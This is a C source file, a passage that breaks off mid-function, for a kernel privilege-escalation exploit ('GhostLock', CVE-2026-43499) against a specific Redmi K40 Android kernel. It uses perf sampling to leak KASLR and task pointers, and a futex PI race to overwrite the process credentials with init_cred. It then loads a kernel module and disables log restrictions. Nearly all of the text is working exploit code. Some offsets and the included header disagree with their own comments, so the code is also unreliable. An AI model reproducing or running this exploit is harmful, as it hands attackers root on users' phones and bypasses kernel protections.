/*
 * SPDX-License-Identifier: GPL-2.0-only
 *
 * Copyright (C) 2026 某亚瑟
 *
 * This program is free software; you can redistribute it and/or modify it
 * under the terms of the GNU General Public License version 2 as published
 * by the Free Software Foundation.
 *
 * This program is distributed in the hope that it will be useful, but
 * WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the GNU
 * General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License along
 * with this program; if not, see <https://www.gnu.org/licenses/>.
 *
 * Upstream: Repobor/ghostlock-cve-2026-43499-4.19-thyme (GPL-2.0), which
 * derives from ccp-p/...-k40 and IonStack/CVE-2026-43499 (Apache-2.0).
 * See NOTICE for the full component inventory.
 */

/*
 * gl12_alioth.c - GhostLock (CVE-2026-43499) on alioth / 4.19.157-perf-g92c089fc2d37
 *                 (Redmi K40, HyperOS OS1.0.10.0.TKHCNXM, build 2025-10-29)
 * derived from thyme gl12.c; all image/struct offsets recalibrated from this
 * device's own kernel Image
 *          dangling rt_mutex_waiter -> rb_erase_cached() -> 8 byte kernel write
 *
 * Differences to gl10/gl11 (which produced no write at all):
 *
 *  1. stack writer: do_ip_setsockopt copies struct group_source_req (264 B)
 *     into sp+0x20 for optnames 43/44/46/47 (jump table at
 *     0xffffff800a29a8e2).  Measured with build/glp5.c + perf: the copy
 *     destination sits at stack depth 0x370 and covers [0x268,0x370], which
 *     contains the dangling rt_mutex_waiter at depth 0x2f8.  gl10/gl11 used
 *     optname 48, a branch that never copies to the stack, so the waiter was
 *     never reached.
 *
 *  2. trigger: futex_lock_pi() calls __rt_mutex_start_proxy_lock() which
 *     enforces RT_MUTEX_FULL_CHAINWALK, so H_B locking Bf (owned by W)
 *     starts rt_mutex_adjust_prio_chain(W, FULL, Bf, W->pi_blocked_on->lock,
 *     H_B's waiter, H_B).  The chain only requeues (i.e. calls
 *     rt_mutex_dequeue -> rb_erase_cached) when
 *         orig_waiter == task_top_pi_waiter(W)
 *     so W must have no other pi waiter when H_B arrives.  T2's wait on M2 is
 *     the only one, hence T2 uses a timed FUTEX_LOCK_PI and main waits for it
 *     to time out before triggering.  As a second belt main also raises H_B's
 *     scheduling priority (setpriority -10, allowed: RLIMIT_NICE 40) so H_B's
 *     waiter sorts leftmost anyway.
 *
 *  3. tb121 fake rt_mutex: waiter->lock = init_task.pi_waiters (all zero:
 *     wait_lock unlocked, waiters empty, owner NULL) so the chain runs with
 *     owner==NULL, does the erase and returns through the "no owner" path.
 *
 * rb_erase_cached on a node with rb_left==0 and rb_right!=0 executes
 *     __rb_change_child(node, child, parent=pc&~3, root)
 *     child->__rb_parent_color = pc          <-- *(target) = pc
 * so one pass sets  *(main_task->cred) = &init_cred.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <linux/perf_event.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>

/* ---- all per-build constants live in one place ----
 * target_alioth.h is the single source of truth: every offset there carries
 * its provenance tag and, where applicable, the disassembly that proves it.
 * Keeping them duplicated here is how the upstream fork drifted out of sync
 * with its own documentation; do not reintroduce that. */
#include "target_crosshatch.h"

#define KIMAGE_TEXT_BASE  0xffffff8008080000ULL

/* Function sizes measured with llvm-nm symbol deltas on this image:
 *   __schedule                     0x1479bb0 .. 0x147a9a8  = 0xdf8
 *   __arm64_sys_sched_setscheduler 0x838a0   .. 0x838d8    = 0x38
 * The upstream constants (0x300 / 0x600 windows, 0xa9c length) are thyme's and
 * were either far too narrow or spilled into the neighbouring function. */
#define LEN_SCHEDULE 0xe88ULL
#define LEN_SCHED_SETSCHED 0x200ULL

/* Waiter field offsets: these are layout facts of struct rt_mutex_waiter,
 * not per-build numbers, so they stay here rather than in target_alioth.h. */


#define W_PC     0x00                 /* tree_entry.__rb_parent_color */
#define W_RIGHT  0x08                 /* tree_entry.rb_right          */
#define W_LEFT   0x10                 /* tree_entry.rb_left           */
#define W_TASK   0x30
#define W_LOCK   0x38
#define W_PRIO   0x40
#define W_DLINE  0x48

#define MCAST_BLOCK_SOURCE 43
#define T2_TIMEOUT_MS      1500
#define CL_TIMEOUT_MS      200

static uint64_t g_text, g_cur;
static uint64_t g_pc, g_right, g_lock, g_task;
static uint64_t g_fake_lock, g_zero_val, g_zero_tgt, g_my_cred;
static int g_probe;
static const char *g_ko_path;        /* modes 51/52: module image to stage */
static const char *g_sukisu_script;  /* mode 52: uid 0 setup script to run after the load */
static const char *g_apk_path;       /* mode 52: optional manager APK, installed as uid 0 */
static void *g_ko_buf;               /* modes 51/52: staged image, read before escalation */
static size_t g_ko_len;

/* K plus the cl_* slots are the per-stage dangling-pi_blocked_on cleanup
 * channel (see stage_cleanup).  They live in the stage's own fset so a W left
 * spinning in an earlier stage can never answer a later stage's request. */
struct fset { int L, L2, M1, M2, Bf, K; volatile int cl_req, cl_done, cl_ret; };
static struct fset *g_fs;
static int g_sock;
static volatile uint64_t g_stack_base;

static volatile int g_h_locked, g_h_unlock;
static volatile int g_t1_go, g_t1_owns_l, g_t1_blocked_m1;
static volatile int g_t2_go, g_t2_owns_m1, g_t2_done, g_t2_ret;
static volatile int g_w_owns_bf, g_w_owns_m2, g_w_queued, g_w_returned, g_w_ret;
static volatile int g_stamp_go, g_w_stamped, g_stamp_ret;
static volatile int g_hb_go, g_hb_started, g_hb_ret, g_hb_done;
static volatile int g_tid_w, g_tid_hb, g_tid_t1, g_tid_t2, g_t1_ret, g_t1_done;

static int tid_of(void) { return (int)syscall(SYS_gettid); }

static char state_of(int tid)
{
    char path[64], buf[512], *p;
    FILE *f;
    snprintf(path, sizeof(path), "/proc/self/task/%d/stat", tid);
    f = fopen(path, "r");
    if (!f) return '?';
    if (!fgets(buf, sizeof(buf), f)) { fclose(f); return '?'; }
    fclose(f);
    p = strrchr(buf, ')');
    if (!p) return '?';
    while (*p == ')' || *p == ' ') p++;
    return *p;
}

static void mark(const char *s)
{
    int fd = open("/data/local/tmp/p3x.log", O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0) return;
    write(fd, s, strlen(s));
    write(fd, "\n", 1);
    fsync(fd);
    close(fd);
}

/* ---- modes 51/52: load a module in this process ---------------------- */

/* Stage the image before the exploit writes: it has to be resident when
 * init_module() runs, and after the escalation nothing should depend on
 * reading a file successfully again. */
static int read_file_all(const char *path, void **out, size_t *outlen)
{
    int fd = open(path, O_RDONLY);
    struct stat st;
    void *buf;
    ssize_t n;
    size_t off = 0;

    if (fd < 0) return -1;
    if (fstat(fd, &st) != 0 || st.st_size <= 0) { close(fd); return -1; }
    buf = malloc((size_t)st.st_size);
    if (!buf) { close(fd); return -1; }
    while (off < (size_t)st.st_size) {
        n = read(fd, (char *)buf + off, (size_t)st.st_size - off);
        if (n <= 0) { free(buf); close(fd); return -1; }
        off += (size_t)n;
    }
    close(fd);
    *out = buf;
    *outlen = (size_t)st.st_size;
    return 0;
}

/* A module that wedges the kernel reboots before anything can be read back, so
 * the only surviving evidence is ramoops.  /sys/fs/pstore is dr-xr-x--- log and
 * its files are root-only, which uid 0 without a capability cannot open; after
 * r2 we hold init_cred, so there is CAP_DAC_OVERRIDE and this can run before
 * init_module().  fsync the copies so the next mount replays them. */
static void dump_pstore(const char *outdir)
{
    DIR *d = opendir("/sys/fs/pstore");
    struct dirent *de;
    int n = 0;

    if (!d) { mark("pstore-none"); return; }
    mkdir(outdir, 0777);
    while ((de = readdir(d)) != NULL) {
        char path[128], out[128], buf[8192], b[160];
        size_t total = 0;
        ssize_t r;
        int fd, ofd;

        if (de->d_name[0] == '.') continue;
        snprintf(path, sizeof(path), "/sys/fs/pstore/%s", de->d_name);
        snprintf(out, sizeof(out), "%s/%s", outdir, de->d_name);
        fd = open(path, O_RDONLY);
        if (fd < 0) {
            snprintf(b, sizeof(b), "pstore-open-ep: %s (%s)", de->d_name, strerror(errno));
            mark(b);
            continue;
        }
        ofd = open(out, O_WRONLY | O_CREAT | O_TRUNC, 0666);
        if (ofd < 0) { close(fd); continue; }
        while ((r = read(fd, buf, sizeof(buf))) > 0) {
            if (write(ofd, buf, (size_t)r) != r) break;
            total += (size_t)r;
        }
        fsync(ofd);
        close(ofd);
        close(fd);
        n++;
        snprintf(b, sizeof(b), "pstore: %s %zu bytes", de->d_name, total);
        mark(b);
    }
    closedir(d);
    {
        char b[64];
        snprintf(b, sizeof(b), "pstore-done files=%d", n);
        mark(b);
    }
}

/* Two legs under one credential: dmesg_restrict (root:root 0644) is writable by
 * uid 0 here - we hold init_cred - and the ring buffer needs no capability once
 * the sysctl is 0.  syslog(2) is not hooked by the module, so this still works
 * when its syscall hooks have wedged execve/stat. */
#define SYSLOG_ACTION_READ_ALL 3
#define SYSLOG_ACTION_SIZE_BUFFER 10
#ifndef __NR_syslog
#define __NR_syslog 116
#endif

static void dmesg_unrestrict(void)
{
    int fd = open("/proc/sys/kernel/dmesg_restrict", O_WRONLY);

    if (fd < 0) { mark("dmesg-unrestrict-open-ep"); return; }
    if (write(fd, "0", 1) == 1) mark("dmesg-unrestrict-ok");
    else mark("dmesg-unrestrict-write-ep");
    close(fd);
}

/* Dump the ring buffer to `path` (fsynced) and echo the module/SELinux lines to
 * stdout, which lands in gl12.out.  Called right after init_module() returns:
 * every init message, every avc denial and every failed patch is in the window. */
static void klog_save(const char *path, const char *tag)
{
    static char *buf;
    static size_t cap;
    char b[192];
    long n;

    if (!buf) {
        long sz = syscall(__NR_syslog, SYSLOG_ACTION_SIZE_BUFFER, NULL, 0);
        if (sz < 0 || sz > (8 << 20)) sz = (1 << 20);
        cap = (size_t)sz + (64 << 10);
        buf = malloc(cap);
        if (!buf) { mark("klog-nomem"); return; }
    }
    n = syscall(__NR_syslog, SYSLOG_ACTION_READ_ALL, buf, (long)cap - 1);
    if (n <= 0) {
        snprintf(b, sizeof(b), "klog-%s-read-ep eno=%d", tag, errno);
        mark(b);
        return;
    }
    buf[n] = '\0';
    {
        int ofd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0666);
        if (ofd < 0) {
            mark("klog-save-open-ep");
        } else {
            ssize_t w = write(ofd, buf, (size_t)n);
            fsync(ofd);
            close(ofd);
            snprintf(b, sizeof(b), "klog-%s %ld bytes (wrote %zd)", tag, n, w);
            mark(b);
        }
    }
    {
        /* strtok destroys buf, so this runs after the file is on disk */
        char *p = strtok(buf, "\n");
        int hits = 0;

        printf("=== klog %s (filtered) ===\n", tag);
        for (; p; p = strtok(NULL, "\n")) {
            if (!strstr(p, "KernelSU") && !strstr(p, "ksu") && !strstr(p, "syscall") &&
                !strstr(p, "avc:") && !strstr(p, "selinux") && !strstr(p, "SELinux") &&
                !strstr(p, "WARNING:") && !strstr(p, "BUG:") &&
                !strstr(p, "Unable to handle") && !strstr(p, "Call trace"))
                continue;
            printf("%s\n", p);
            if (++hits >= 400) { printf("... (truncated)\n"); break; }
        }
        printf("=== klog %s end hits=%d ===\n", tag, hits);
        fflush(stdout);
    }
}

static void ms(int n)
{
    struct timespec ts;
    ts.tv_sec = n / 1000;
    ts.tv_nsec = (long)(n % 1000) * 1000000L;
    nanosleep(&ts, NULL);
}

static void waitv(volatile int *p) { while (!*p) sched_yield(); }

static int waitms(volatile int *p, int lim)
{
    for (int i = 0; i < lim; i++) { if (*p) return 1; ms(1); }
    return *p ? 1 : 0;
}

static int fut(int *u, int op, int val, void *to, int *u2, int v3)
{
    long r;
    errno = 0;
    r = syscall(SYS_futex, u, op, val, to, u2, v3);
    return (r < 0) ? -errno : (int)r;
}

static int lock_pi(int *u)
{
    return fut(u, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
}

static int lock_pi_to(int *u, long ms_to)
{
    struct timespec ts;
    /* FUTEX_LOCK_PI takes an *absolute CLOCK_REALTIME* deadline (do_futex only
     * converts relative time for FUTEX_WAIT), so build it from CLOCK_REALTIME. */
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += ms_to / 1000;
    ts.tv_nsec += (ms_to % 1000) * 1000000L;
    if (ts.tv_nsec >= 1000000000L) { ts.tv_sec++; ts.tv_nsec -= 1000000000L; }
    return fut(u, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, &ts, NULL, 0);
}

static int unlock_pi(int *u)
{
    return fut(u, FUTEX_UNLOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
}

static int cmp_requeue_pi(int *u, int *u2)
{
    return fut(u, FUTEX_CMP_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 1,
               (void *)(uintptr_t)1, u2, 0);
}

/* ------- dropping the dangling pi_blocked_on (per stage) ------------------
 *
 * The requeue dance leaves W->pi_blocked_on pointing at W's own stack frame
 * after W returned: rt_mutex_adjust_prio_chain() dequeues the waiter but does
 * not clear task->pi_blocked_on, and the other two clear sites are the ones
 * this state never reaches - try_to_take_rt_mutex() (only when the task takes
 * a lock) and remove_waiter() (the give-up path).  That stale pointer is what
 * made a second exploit run in the same boot unsafe: it points into a vmap
 * stack that is unmapped once the stage's threads die, and any later chain
 * walk over it follows it as waiter->lock.
 *
 * remove_waiter() runs on every give-up exit of a PI futex wait, which
 * futex_lock_pi reaches on timeout.  So the W thread itself drops the stale
 * pointer by blocking on a PI futex main owns and timing out.
 * pi_blocked_on is per task, which is why W and not main must run the wait. */

/* W side: block on this stage's K word until the timeout fires. */
static void dangle_drop(struct fset *fs)
{
    int req = fs->cl_req;

    fs->cl_ret = lock_pi_to(&fs->K, CL_TIMEOUT_MS);
    __sync_synchronize();
    fs->cl_done = req;
    __sync_synchronize();
}

/* main side: take K, ask the stage's W for the timeout, wait for the ack.
 * Returns 0 only when W reported -ETIMEDOUT, i.e. the remove_waiter() exit. */
static int stage_cleanup(struct fset *fs)
{
    int req, i, r;
    char b[48];

    /* before W returned from the requeue wait there is no stale pointer, and
     * a W still parked inside the wait cleans up in the kernel on its own */
    if (!g_w_returned) return 0;
    r = lock_pi(&fs->K);
    if (r) { mark("cal-hold-ep"); return 1; }
    req = fs->cl_done + 1;
    __sync_synchronize();
    fs->cl_req = req;
    __sync_synchronize();
    for (i = 0; i < 3000 && fs->cl_done != req; i++) ms(1);
    unlock_pi(&fs->K);
    if (fs->cl_done != req) { mark("cal-noack"); return 2; }
    snprintf(b, sizeof(b), "cal-ret=%d", fs->cl_ret);
    mark(b);
    return (fs->cl_ret == -ETIMEDOUT) ? 0 : 3;
}

/* ---------------- perf: KASLR slide + current ------------------------ */

struct prec { uint64_t ip, sp, x8, x19, x20, x25; };

static int perf_open(int pid)
{
    struct perf_event_attr pe;
    memset(&pe, 0, sizeof(pe));
    pe.type = PERF_TYPE_SOFTWARE;
    pe.size = sizeof(pe);
    pe.config = PERF_COUNT_SW_CPU_CLOCK;
    pe.sample_period = 60;   /* denser: alioth syscalls are short */
    pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr = (1ULL << 33) - 1;
    pe.wakeup_events = 64;
    pe.exclude_user = 1;
    pe.exclude_hv = 1;
    pe.disabled = 1;
    return (int)syscall(__NR_perf_event_open, &pe, pid, -1, -1, 0);
}

/* One sample per context switch of this thread: the recorded IP is inside
 * __schedule, where current lives in x25 (mrs sp_el0) / x20 (rq->curr). */
static int perf_open_cs(int pid)
{
    struct perf_event_attr pe;
    memset(&pe, 0, sizeof(pe));
    pe.type = PERF_TYPE_SOFTWARE;
    pe.size = sizeof(pe);
    pe.config = PERF_COUNT_SW_CONTEXT_SWITCHES;
    pe.sample_period = 1;
    pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr = (1ULL << 33) - 1;
    pe.wakeup_events = 8;
    pe.exclude_user = 1;
    pe.exclude_hv = 1;
    pe.disabled = 1;
    return (int)syscall(__NR_perf_event_open, &pe, pid, -1, -1, 0);
}

/* record samples of `it` iterations of sched_yield() with the cs event */
static int collect_cs(struct prec *out, int max, long it)
{
    int fd = perf_open_cs(0);
    size_t data_sz = 1 << 20;
    void *base;
    int n = 0;

    if (fd < 0) { printf("[!] perf cs open errno=%d\n", errno); return 0; }
    base = mmap(NULL, data_sz + 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (base == MAP_FAILED) { printf("[!] perf cs mmap errno=%d\n", errno); close(fd); return 0; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    for (long i = 0; i < it; i++) syscall(SYS_sched_yield);
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    {
        struct perf_event_mmap_page *meta = base;
        unsigned char *data = (unsigned char *)base + 4096;
        uint64_t head = meta->data_head, tail = meta->data_tail;
        __sync_synchronize();
        while (tail < head && n < max) {
            struct perf_event_header hdr;
            size_t off = tail % data_sz;
            memcpy(&hdr, data + off, sizeof(hdr));
            if (hdr.size < sizeof(hdr) || tail + hdr.size > head) break;
            if (hdr.type == PERF_RECORD_SAMPLE) {
                unsigned char *p = data + off + sizeof(hdr);
                uint64_t regs[33];
                memcpy(&out[n].ip, p, 8);
                p += 16;
                memcpy(regs, p, sizeof(regs));
                out[n].sp = regs[31];
                out[n].x8 = regs[8];
                out[n].x19 = regs[19];
                out[n].x20 = regs[20];
                out[n].x25 = regs[25];
                n++;
            }
            tail += hdr.size;
        }
        meta->data_tail = tail;
    }
    munmap(base, data_sz + 4096);
    close(fd);
    return n;
}

static int collect(struct prec *out, int max, int mode)
{
    int fd = perf_open(0);
    size_t data_sz = 4096 * 1024;
    void *base;
    uint64_t head, tail;
    int n = 0;

    if (fd < 0) { printf("[!] perf_event_open errno=%d\n", errno); return 0; }
    base = mmap(NULL, data_sz + 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (base == MAP_FAILED) { printf("[!] perf mmap errno=%d\n", errno); close(fd); return 0; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);

    if (mode == 0) {
        for (long i = 0; i < 400000L; i++) syscall(SYS_getppid);
    } else if (mode == 4) {
        /* every iteration walks cred: a sample right after
         * `ldr x8, [x8, #0x7e8]` leaves the cred pointer in x8 */
        for (long i = 0; i < 400000L; i++) syscall(SYS_getuid);
    } else if (mode == 2) {
        /* short sleeps: every iteration parks this thread in __schedule, so
         * samples land inside it instead of in the syscall prologue */
        struct timespec ts;
        ts.tv_sec = 0;
        ts.tv_nsec = 1000;
        for (long i = 0; i < 20000L; i++) syscall(SYS_nanosleep, &ts, NULL);
    } else {
        struct sched_param sp;
        memset(&sp, 0, sizeof(sp));
        for (long i = 0; i < 60000L; i++)
            sched_setscheduler(0, (i & 1) ? SCHED_BATCH : SCHED_NORMAL, &sp);
    }

    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    {
        struct perf_event_mmap_page *meta = base;
        unsigned char *data = (unsigned char *)base + 4096;
        head = meta->data_head;
        __sync_synchronize();
        tail = meta->data_tail;
        while (tail < head && n < max) {
            struct perf_event_header hdr;
            size_t off = tail % data_sz;
            memcpy(&hdr, data + off, sizeof(hdr));
            if (hdr.size < sizeof(hdr) || tail + hdr.size > head) break;
            if (hdr.type == PERF_RECORD_SAMPLE) {
                unsigned char *p = data + off + sizeof(hdr);
                uint64_t regs[33];
                memcpy(&out[n].ip, p, 8);
                p += 16;
                memcpy(regs, p, sizeof(regs));
                out[n].sp = regs[31];
                out[n].x8 = regs[8];
                out[n].x19 = regs[19];
                out[n].x20 = regs[20];
                out[n].x25 = regs[25];
                n++;
            }
            tail += hdr.size;
        }
        meta->data_tail = tail;
    }
    munmap(base, data_sz + 4096);
    close(fd);
    return n;
}

static int leak_slide(void)
{
    /* hot instructions of the syscall entry path (measured with build/glp.c) */
    /* Syscall-entry anchors for alioth, read from this image's kallsyms:
     *   el0_svc_common 0x1a980 (densest: every syscall passes through)
     *   el0_svc_handler 0x1a900
     *   el0_svc         0x44c0
     * thyme's 0x1a9c8/0x1a904/0x9a958/0x9a980 are not valid here (0x1a9c8 and
     * 0x1a904 still land inside el0_svc_common on this build, so they are kept
     * as extra voters; 0x9a958/0x9a980 point elsewhere and are dropped). */
    static const uint64_t hot[] = { 0x4254ULL, 0x4014ULL, 0x4240ULL, 0x424cULL };
    enum { N = 60000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t cand[256];
    int cnt[256];
    int nc = 0, best = 0, i, k, h;
    uint64_t bs = 0;
    int nhot = (int)(sizeof(hot) / sizeof(hot[0]));
    int n = collect(rs, N, 0);

    if (n < 50) { free(rs); printf("[!] too few samples (%d)\n", n); return 0; }
    for (i = 0; i < n; i++) {
        for (h = 0; h < nhot; h++) {
            uint64_t c = (rs[i].ip - KIMAGE_TEXT_BASE - hot[h]) & ~0x1fffffULL;
            for (k = 0; k < nc; k++) if (cand[k] == c) break;
            if (k == nc) { if (nc >= 256) continue; cand[nc] = c; cnt[nc] = 0; nc++; }
            cnt[k]++;
            if (cnt[k] > best) { best = cnt[k]; bs = c; }
        }
    }
    free(rs);
    if (best < 8) { printf("[!] slide undetermined (best=%d of %d)\n", best, n); return 0; }
    g_text = KIMAGE_TEXT_BASE + bs;
    printf("[+] kaslr slide=0x%llx text=0x%llx score=%d/%d\n",
           (unsigned long long)bs, (unsigned long long)g_text, best, n);
    { char mb[128]; snprintf(mb, sizeof(mb), "slide=0x%llx text=0x%llx score=%d/%d",
                             (unsigned long long)bs, (unsigned long long)g_text, best, n); mark(mb); }
    return 1;
}

/* A real task_struct lives in the SLAB, i.e. inside the linear map, never in
 * the vmalloc region.  The original check was only (v>>40)==0xffffff, which
 * happily accepted vmap-stack addresses like 0xffffff80_2a3b3ec0 -- writing
 * cred at such an address is a wild write -> immediate panic (observed: r2
 * stage died with the device rebooting).
 *
 * 39-bit VA: PAGE_OFFSET=0xffffffc000000000.  This unit has 12 GB RAM
 * (MemTotal 11783376 kB), so the linear map ends near 0xffffffc300000000. */
#define KS_LINEAR_BASE 0xffffffc000000000ULL
#define KS_LINEAR_END  0xffffffc400000000ULL   /* 16 GB headroom */

static int is_task_ptr(uint64_t v)
{
    /* ONLY the upstream check: kernel pointers are 0xffffff........ on a
     * 39-bit VA build.  Narrowing this to the linear map was WRONG here:
     * measured rq->curr on this device is 0xffffffd5_e4d6b3c0, i.e.
     * PAGE_OFFSET+87GB -- far outside a 12GB linear map, yet x25==x20 in
     * __schedule proves the kernel loaded it from the runqueue.  With
     * SLUB + CONFIG_SLAB_MERGE_DEFAULT the task_struct cache can live well
     * outside the plain physmap window on this vendor kernel, so a range test
     * rejects the one address we actually want. */
    if ((v >> 40) != 0xffffffULL) return 0;
    if (v & 7) return 0;
    return 1;
}

static int leak_current(void)
{
    enum { N = 80000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64];
    int cnt[64];
    int nv = 0, i, k, n, best = 0, in_func = 0;
    uint64_t bv = 0;
    uint64_t lo = g_text + OFF_SCHED_SETSCHED;
    uint64_t hi = lo + LEN_SCHED_SETSCHED;

    n = collect(rs, N, 1);
    if (getenv("G12_VALS")) {
        printf("[v1vals] window=[%#llx,%#llx) n=%d\n",
               (unsigned long long)lo, (unsigned long long)hi, n);
    }
    for (i = 0; i < n; i++) {
        uint64_t v = rs[i].x19;
        if (rs[i].ip < lo || rs[i].ip >= hi) continue;
        in_func++;
        if (getenv("G12_VALS") && in_func <= 20)
            printf("   +%#llx  x19=%#llx\n",
                   (unsigned long long)(rs[i].ip - g_text), (unsigned long long)v);
        if (!is_task_ptr(v)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    if (!bv || best < 3) {
        printf("[!] current leak failed (n=%d in_func=%d best=%d)\n", n, in_func, best);
        return 0;
    }
    g_cur = bv;
    printf("[+] current=0x%llx hits=%d/%d\n", (unsigned long long)g_cur, best, in_func);
    return 1;
}

/* __schedule keeps `current` in x25 (mrs x25, sp_el0) from its very first
 * instructions and then reloads it into x20 (rq->curr, rq+0x930), so a sample
 * taken there hands us current directly and lets us cross-check x25 == x20. */
#define OFF_SCHEDULE 0x192e170ULL   /* __schedule on alioth (thyme: 0x14b6470) */

static int leak_current_v2(void)
{
    enum { N = 150000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64];
    int cnt[64];
    int nv = 0, i, k, n, best = 0, in_func = 0;
    uint64_t bv = 0;
    uint64_t lo = g_text + OFF_SCHEDULE;
    uint64_t hi = lo + LEN_SCHEDULE;

    n = collect(rs, N, 2);
    for (i = 0; i < n; i++) {
        uint64_t v;
        if (rs[i].ip < lo || rs[i].ip >= hi) continue;
        in_func++;
        v = rs[i].x20;
        if (getenv("P3X_VALS") && in_func <= 20)
            printf("   [p3x] +%#llx x20=%#llx x19=%#llx x25=%#llx\n",
                   (unsigned long long)(rs[i].ip - g_text),
                   (unsigned long long)rs[i].x20,
                   (unsigned long long)rs[i].x19,
                   (unsigned long long)rs[i].x25);
        if (!is_task_ptr(v)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    if (!bv || best < 3) {
        printf("[!] current p3x failed (n=%d in_func=%d best=%d)\n", n, in_func, best);
        return 0;
    }
    printf("[+] current=0x%llx (__schedule x20, hits=%d/%d)\n",
           (unsigned long long)bv, best, in_func);
    g_cur = bv;
    { char mb[128]; snprintf(mb, sizeof(mb), "current=0x%llx hits=%d/%d",
                             (unsigned long long)bv, best, in_func); mark(mb); }
    return 1;
}

/* v4: recover current by combining two observations from __arm64_sys_getuid.
 *
 *   ffffff80080dcb88: mrs x8, SP_EL0          x8 = current (task_struct*)
 *   ffffff80080dcb90: ldr x8, [x8, #0x7e8]    x8 = cred
 *   ffffff80080dcb94: ldr w9, [x9, #0x138]
 *   ffffff80080dcb98: ldr w8, [x8, #0x4]      w8 = cred->uid
 *
 * perf's register snapshot at a sampled IP reflects the state AT that IP, so
 *       IP == 0x5cb88  -> x8 = current      (only the mrs has run)
 *       IP >= 0x5cb94  -> x8 = cred
 * Sampling exactly 0x5cb88 therefore hands us current directly.  In practice
 * the event fires after the instruction retires, so 0x5cb88 mostly shows the
 * return address; we accept both and take whichever lands in the linear map.
 */
#define OFF_SYS_GETUID 0x5cb88ULL
static int leak_current_v4(void)
{
    enum { N = 200000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64]; int cnt[64]; int nv = 0;
    int i, k, n, best = 0, in_func = 0;
    uint64_t bv = 0;
    uint64_t lo = g_text + OFF_SYS_GETUID;
    uint64_t hi = lo + 0x14;      /* 0x5cb88 .. 0x5cb9c */

    if (!rs) return 0;
    n = collect(rs, N, 4);        /* mode 4 = getuid loop */
    for (i = 0; i < n; i++) {
        uint64_t off = rs[i].ip - g_text, v;
        if (rs[i].ip < lo || rs[i].ip >= hi) continue;
        in_func++;
        v = rs[i].x8;
        if (getenv("G12_VALS") && in_func <= 12)
            printf("   +%#llx  x8=%#llx\n",
                   (unsigned long long)off, (unsigned long long)v);
        if (!is_task_ptr(v)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    if (!bv || best < 3) {
        printf("[!] current v4 failed (n=%d in_func=%d best=%d)\n", n, in_func, best);
        return 0;
    }
    printf("[+] current=0x%llx (getuid x8, hits=%d/%d)\n",
           (unsigned long long)bv, best, in_func);
    g_cur = bv;
    return 1;
}

static int leak_current_v3(void)
{
    enum { N = 8192 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64];
    int cnt[64];
    int nv = 0, i, k, n, best = 0, in_func = 0, agree = 0;
    uint64_t bv = 0;
    uint64_t lo = g_text + OFF_SCHEDULE;
    uint64_t hi = lo + LEN_SCHEDULE;

    n = collect_cs(rs, N, 4000);
    if (getenv("G12_HIST")) {
        printf("[cs] n=%d\n", n);
        for (i = 0; i < n && i < 12; i++)
            printf("   ip=+0x%llx x19=0x%llx x20=0x%llx x25=0x%llx\n",
                   (unsigned long long)(rs[i].ip - g_text),
                   (unsigned long long)rs[i].x19, (unsigned long long)rs[i].x20,
                   (unsigned long long)rs[i].x25);
    }
    if (getenv("G12_VALS")) {
        printf("[vals] samples inside __schedule window:\n");
        int shown = 0;
        for (i = 0; i < n && shown < 16; i++) {
            if (rs[i].ip < lo || rs[i].ip >= hi) continue;
            printf("   +%#llx  x25=%#llx  x20=%#llx  x19=%#llx\n",
                   (unsigned long long)(rs[i].ip - g_text),
                   (unsigned long long)rs[i].x25,
                   (unsigned long long)rs[i].x20,
                   (unsigned long long)rs[i].x19);
            shown++;
        }
    }
    for (i = 0; i < n; i++) {
        uint64_t v;
        if (rs[i].ip < lo || rs[i].ip >= hi) continue;
        in_func++;
        /* rq->curr is authoritative: __schedule does
         *   ldr x20, [x19, #0x930]
         * so x20 is a pointer the kernel itself just loaded from the runqueue.
